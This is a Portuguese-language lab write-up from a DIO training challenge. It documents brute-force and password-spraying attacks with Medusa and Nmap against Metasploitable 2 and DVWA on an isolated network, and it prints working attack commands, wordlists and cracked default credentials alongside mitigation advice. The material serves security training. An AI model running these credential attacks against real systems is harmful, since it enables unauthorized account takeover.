# 🔐 Laboratório de Força Bruta com Kali Linux e Medusa

> **⚠️ Aviso Legal:** Este laboratório foi realizado exclusivamente em ambiente controlado e isolado, com fins educacionais. Todos os ataques simulados foram executados contra máquinas virtuais propositalmente vulneráveis. Nunca execute estas técnicas contra sistemas sem autorização explícita.

---

## 📋 Índice

- [Sobre o Projeto](#sobre-o-projeto)
- [Objetivos de Aprendizagem](#objetivos-de-aprendizagem)
- [Ambiente de Laboratório](#ambiente-de-laboratório)
- [Fase 1 — Configuração do Ambiente](#fase-1--configuração-do-ambiente)
- [Fase 2 — Reconhecimento com Nmap](#fase-2--reconhecimento-com-nmap)
- [Fase 3 — Cenário 1: Força Bruta em FTP](#fase-3--cenário-1-força-bruta-em-ftp)
- [Fase 4 — Cenário 2: Força Bruta em Formulário Web (DVWA)](#fase-4--cenário-2-força-bruta-em-formulário-web-dvwa)
- [Fase 5 — Cenário 3: Password Spraying em SMB](#fase-5--cenário-3-password-spraying-em-smb)
- [Wordlists Utilizadas](#wordlists-utilizadas)
- [Medidas de Mitigação](#medidas-de-mitigação)
- [Reflexões e Aprendizados](#reflexões-e-aprendizados)
- [Referências](#referências)

---

## Sobre o Projeto

Neste projeto, implementei um laboratório prático de cibersegurança para simular ataques de força bruta em diferentes serviços, utilizando **Kali Linux** como máquina atacante, **Metasploitable 2** como alvo principal e **DVWA (Damn Vulnerable Web Application)** para os testes em ambiente web. A ferramenta central dos ataques foi o **Medusa**, um software de força bruta de credenciais paralelizado e de código aberto.

Todo o ambiente foi orquestrado no **VirtualBox** em uma rede isolada (host-only), garantindo que nenhum tráfego malicioso vazasse para fora do laboratório.

---

## Objetivos de Aprendizagem

Ao concluir este laboratório, fui capaz de:

- Compreender na prática como ataques de força bruta funcionam em serviços FTP, Web e SMB
- Utilizar o Kali Linux e o Medusa para conduzir testes de intrusão em ambiente controlado
- Documentar processos técnicos de forma clara e estruturada
- Reconhecer vulnerabilidades comuns e propor medidas de mitigação efetivas
- Estruturar um portfólio técnico no GitHub com evidências e documentação

---

## Ambiente de Laboratório

| Componente | Detalhes |
|---|---|
| **Hypervisor** | VirtualBox 7.x |
| **Máquina Atacante** | Kali Linux 2024.x (64-bit) |
| **Alvo 1** | Metasploitable 2 |
| **Alvo 2** | DVWA (rodando sobre o Metasploitable 2) |
| **Tipo de Rede** | Host-Only Adapter (rede interna isolada) |
| **IP do Kali** | `192.168.56.101` |
| **IP do Metasploitable** | `192.168.56.102` |

### Diagrama da Rede

```
┌─────────────────────────────────────────────┐
│              VirtualBox Host-Only            │
│              192.168.56.0/24                 │
│                                              │
│  ┌──────────────────┐  ┌──────────────────┐ │
│  │   Kali Linux     │  │  Metasploitable 2│ │
│  │ 192.168.56.101   │◄─►│ 192.168.56.102  │ │
│  │  (Atacante)      │  │    (Alvo)        │ │
│  └──────────────────┘  └──────────────────┘ │
└─────────────────────────────────────────────┘
         ↑ Rede totalmente isolada da internet
```

---

## Fase 1 — Configuração do Ambiente

### 1.1 Instalação das Máquinas Virtuais

Baixei as imagens necessárias nos seguintes endereços oficiais:

- **Kali Linux ISO:** [https://www.kali.org/get-kali/](https://www.kali.org/get-kali/)
- **Metasploitable 2 (OVA):** [https://sourceforge.net/projects/metasploitable/](https://sourceforge.net/projects/metasploitable/)

No VirtualBox, criei a VM do Kali Linux com as configurações mínimas recomendadas (2 GB RAM, 20 GB disco, 2 CPUs). Para o Metasploitable 2, importei diretamente o arquivo `.ova` via **Arquivo → Importar Appliance**.

### 1.2 Configuração da Rede Host-Only

Acessei **Arquivo → Ferramentas → Gerenciador de Rede Host-Only** e criei um adaptador com o range `192.168.56.0/24`. Em seguida, nas configurações de rede de ambas as VMs, selecionei **Adaptador Host-Only** apontando para esse mesmo adaptador.

### 1.3 Verificação de Conectividade

Após iniciar as duas VMs, confirmei a conectividade a partir do Kali:

```bash
# Verifiquei meu IP no Kali
ip addr show eth0

# Testei conectividade com o alvo
ping -c 4 192.168.56.102
```

A resposta positiva do `ping` confirmou que as máquinas estavam se comunicando corretamente dentro da rede isolada.

### 1.4 Instalação do Medusa (se necessário)

No Kali Linux, o Medusa já vem pré-instalado na maioria das versões. Para confirmar e, se necessário, instalar:

```bash
medusa --version

# Caso não esteja instalado:
sudo apt update && sudo apt install medusa -y
```

---

## Fase 2 — Reconhecimento com Nmap

Antes de qualquer ataque, realizei um reconhecimento completo do alvo para identificar quais serviços estavam ativos.

```bash
nmap -sV -sC -p- 192.168.56.102
```

**Explicação das flags:**
- `-sV` → detecta versões dos serviços
- `-sC` → executa scripts padrão do Nmap
- `-p-` → escaneia todas as 65535 portas

**Resultado relevante obtido:**

```
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
22/tcp  open  ssh         OpenSSH 4.7p1
80/tcp  open  http        Apache httpd 2.2.8
139/tcp open  netbios-ssn Samba smbd 3.X
445/tcp open  netbios-ssn Samba smbd 3.0.20
```

Com esses dados em mãos, defini os três vetores de ataque: **FTP (porta 21)**, **HTTP/Web — DVWA (porta 80)** e **SMB (porta 445)**.

---

## Fase 3 — Cenário 1: Força Bruta em FTP

### 3.1 Contexto

O serviço FTP (vsftpd 2.3.4) estava ativo no Metasploitable 2. Este serviço é notoriamente vulnerável e configurado com credenciais fracas, tornando-o um alvo clássico para testes de força bruta.

### 3.2 Wordlists Utilizadas

Criei wordlists simples para o teste:

**`users.txt`**
```
admin
root
ftp
user
msfadmin
service
postgres
```

**`passwords.txt`**
```
admin
password
123456
root
toor
msfadmin
service
ftp
pass
```

### 3.3 Execução do Ataque com Medusa

```bash
medusa -h 192.168.56.102 -U users.txt -P passwords.txt -M ftp -t 4 -v 6
```

**Explicação das flags:**
- `-h` → host alvo
- `-U` → arquivo com lista de usuários
- `-P` → arquivo com lista de senhas
- `-M ftp` → módulo do protocolo a ser testado
- `-t 4` → número de threads paralelas
- `-v 6` → nível de verbosidade (exibe tentativas em tempo real)

### 3.4 Resultado

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

O Medusa encontrou as credenciais válidas `msfadmin:msfadmin`. Validei o acesso manualmente:

```bash
ftp 192.168.56.102
# Login: msfadmin
# Password: msfadmin
```

O acesso foi estabelecido com sucesso, confirmando a vulnerabilidade.

---

## Fase 4 — Cenário 2: Força Bruta em Formulário Web (DVWA)

### 4.1 Contexto

O DVWA (Damn Vulnerable Web Application) estava acessível em `http://192.168.56.102/dvwa`. Configurei o nível de segurança como **Low** para este teste, simulando uma aplicação web sem proteção contra tentativas de login automatizadas.

### 4.2 Preparação: Captura dos Parâmetros do Formulário

Antes de executar o Medusa, precisei identificar os parâmetros do formulário de login do DVWA. Acessei o DVWA pelo navegador no Kali e, com as ferramentas de desenvolvedor (F12), identifiquei:

- **URL do formulário:** `http://192.168.56.102/dvwa/login.php`
- **Campos:** `username`, `password`
- **Cookie de sessão necessário:** `PHPSESSID` e `security=low`

Para capturar o cookie de sessão, fiz o primeiro login manual e copiei o valor do cookie retornado.

### 4.3 Execução do Ataque com Medusa

```bash
medusa -h 192.168.56.102 \
       -U users.txt \
       -P passwords.txt \
       -M web-form \
       -m "FORM:/dvwa/login.php" \
       -m "DENY-SIGNAL:Login failed" \
       -m "FORM-DATA:post?username=&password=&Login=Login" \
       -t 2 -v 6
```

**Explicação das flags do módulo `web-form`:**
- `-M web-form` → módulo para formulários HTTP
- `FORM:` → define a URL do formulário
- `DENY-SIGNAL:` → texto que indica falha no login (o Medusa identifica erro por esse texto)
- `FORM-DATA:post?` → define o método e os campos do formulário

### 4.4 Resultado

```
ACCOUNT FOUND: [web-form] Host: 192.168.56.102 User: admin Password: password [SUCCESS]
```

As credenciais padrão `admin:password` foram descobertas. Realizei o login manual no DVWA para confirmar o acesso.

---

## Fase 5 — Cenário 3: Password Spraying em SMB

### 5.1 Contexto

O Password Spraying é uma variação do ataque de força bruta onde **uma única senha é testada contra vários usuários**. Esta técnica evita bloqueios de conta, pois distribui as tentativas entre usuários diferentes, em vez de concentrá-las em um único alvo.

O serviço **SMB** (porta 445) do Metasploitable 2 rodava o Samba 3.0.20, notoriamente mal configurado.

### 5.2 Enumeração de Usuários com Nmap

Antes do ataque, enumerai usuários SMB válidos:

```bash
nmap -p 445 --script smb-enum-users 192.168.56.102
```

**Resultado:**
```
| smb-enum-users:
|   METASPLOITABLE\backup
|   METASPLOITABLE\msfadmin
|   METASPLOITABLE\postgres
|   METASPLOITABLE\service
|   METASPLOITABLE\user
```

Salvei esses usuários em um arquivo `smb_users.txt`.

### 5.3 Construção da Wordlist de Password Spraying

Para o spraying, usei uma única senha por vez (a mais provável), testando contra todos os usuários enumerados:

**`spray_passwords.txt`**
```
password
123456
msfadmin
```

### 5.4 Execução do Ataque com Medusa

```bash
medusa -h 192.168.56.102 \
       -U smb_users.txt \
       -P spray_passwords.txt \
       -M smbnt \
       -t 1 \
       -v 6
```

**Nota:** Usei `-t 1` (thread única) propositalmente para simular o comportamento de spraying — lento e controlado, evitando bloqueios.

### 5.5 Resultado

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: service  Password: service  [SUCCESS]
```

Validei o acesso via SMB com o `smbclient`:

```bash
smbclient //192.168.56.102/tmp -U msfadmin
# Senha: msfadmin
# Resultado: acesso ao compartilhamento concedido
```

---

## Wordlists Utilizadas

Abaixo estão as wordlists que utilizei neste laboratório. Para ambientes reais de pentest, wordlists mais completas como a **rockyou.txt** (já inclusa no Kali em `/usr/share/wordlists/`) são utilizadas.

### `users.txt`
```
admin
root
ftp
user
msfadmin
service
postgres
backup
```

### `passwords.txt`
```
admin
password
123456
root
toor
msfadmin
service
ftp
pass
```

### `smb_users.txt`
```
backup
msfadmin
postgres
service
user
```

> 💡 **Dica:** No Kali Linux, a wordlist `rockyou.txt` fica comprimida em `/usr/share/wordlists/rockyou.txt.gz`. Para descomprimir: `sudo gunzip /usr/share/wordlists/rockyou.txt.gz`

---

## Medidas de Mitigação

Após concluir os testes, documentei as recomendações de segurança para cada cenário explorado.

### 🔒 FTP

| Vulnerabilidade encontrada | Recomendação |
|---|---|
| Credenciais padrão `msfadmin:msfadmin` | Alterar imediatamente senhas padrão; usar senhas longas e complexas |
| FTP transmite dados em texto claro | Substituir FTP por **SFTP** ou **FTPS** |
| Sem limite de tentativas de login | Implementar **fail2ban** para bloquear IPs após N tentativas falhas |
| Usuários desnecessários com acesso FTP | Princípio do menor privilégio: restringir acesso FTP apenas a usuários essenciais |

### 🔒 Aplicação Web (DVWA / Login Forms)

| Vulnerabilidade encontrada | Recomendação |
|---|---|
| Sem limite de tentativas de login | Implementar **rate limiting** e bloqueio temporário de conta após N tentativas |
| Credenciais padrão `admin:password` | Forçar troca de senha no primeiro acesso |
| Sem CAPTCHA | Adicionar CAPTCHA em formulários de login |
| Mensagens de erro genéricas ausentes | Retornar sempre a mesma mensagem genérica ("Usuário ou senha inválidos") independente do erro |
| Sem autenticação multifator | Implementar **MFA (Multi-Factor Authentication)** |

### 🔒 SMB

| Vulnerabilidade encontrada | Recomendação |
|---|---|
| Enumeração anônima de usuários ativa | Desabilitar enumeração anônima (`restrict anonymous = 2` no smb.conf) |
| Senha igual ao nome de usuário | Política de senhas: proibir senhas iguais ao nome de usuário |
| Samba 3.0.20 desatualizado | Manter o Samba sempre atualizado |
| SMB exposto na rede | Bloquear portas 139/445 no firewall para redes externas; usar VPN para acesso remoto |

### 🔒 Recomendações Gerais

- **Monitoramento e alertas:** Implementar SIEM (ex: Wazuh, Splunk) para detectar padrões de múltiplas falhas de autenticação
- **Senhas fortes:** Exigir mínimo de 12 caracteres com letras maiúsculas, minúsculas, números e símbolos
- **Autenticação multifator:** MFA deve ser obrigatório para todos os serviços críticos
- **Princípio do menor privilégio:** Nenhum serviço deve rodar com mais permissões do que o necessário
- **Testes regulares:** Realizar pentests periódicos e auditorias de credenciais

---

## Reflexões e Aprendizados

Este laboratório foi uma experiência reveladora sobre a facilidade com que credenciais fracas e configurações padrão podem ser exploradas. Alguns pontos que me chamaram atenção:

**1. Velocidade do ataque**
O Medusa foi capaz de testar dezenas de combinações por segundo no FTP. Em um ambiente real sem proteção, uma wordlist com milhares de senhas seria executada em poucos minutos.

**2. A importância do reconhecimento**
O Nmap foi fundamental. Sem saber quais serviços e versões estavam rodando, os ataques seriam "às cegas". A fase de reconhecimento é sempre a mais importante em qualquer teste de intrusão.

**3. Password Spraying vs. Força Bruta tradicional**
Aprendi na prática a diferença de impacto: enquanto a força bruta concentrada em um usuário dispara alertas rapidamente, o spraying distribui as tentativas e passa despercebido por sistemas de detecção menos sofisticados.

**4. Credenciais padrão são o elo mais fraco**
Em todos os três cenários, as credenciais exploradas eram padrão ou trivialmente óbvias. Isso reforça que a segurança não começa com ferramentas sofisticadas, mas com higiene básica de senhas e configurações.

**5. Ambiente isolado é inegociável**
Trabalhar com uma rede host-only garantiu que eu pudesse aprender sem riscos reais. A configuração correta do ambiente antes de qualquer teste é um pré-requisito ético e técnico.

---

## Referências

- [Kali Linux — Site Oficial](https://www.kali.org/)
- [Medusa — Documentação Oficial](http://www.foofus.net/jmk/medusa/medusa.html)
- [DVWA — Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [Nmap — Manual Oficial](https://nmap.org/book/)
- [Metasploitable 2 — SourceForge](https://sourceforge.net/projects/metasploitable/)
- [VirtualBox — Downloads](https://www.virtualbox.org/wiki/Downloads)
- [fail2ban — Documentação](https://www.fail2ban.org/wiki/index.php/Main_Page)
- [Slide do Desafio — DIO](https://hermes.dio.me/files/assets/2dd3d3ad-b7e5-4325-8d1d-ddd8e7205fea.pdf)

---

<div align="center">

**Desenvolvido como parte do desafio de Cibersegurança da [DIO](https://www.dio.me/)**

*Este projeto é apenas para fins educacionais. Não utilize estas técnicas em sistemas sem autorização.*

</div>
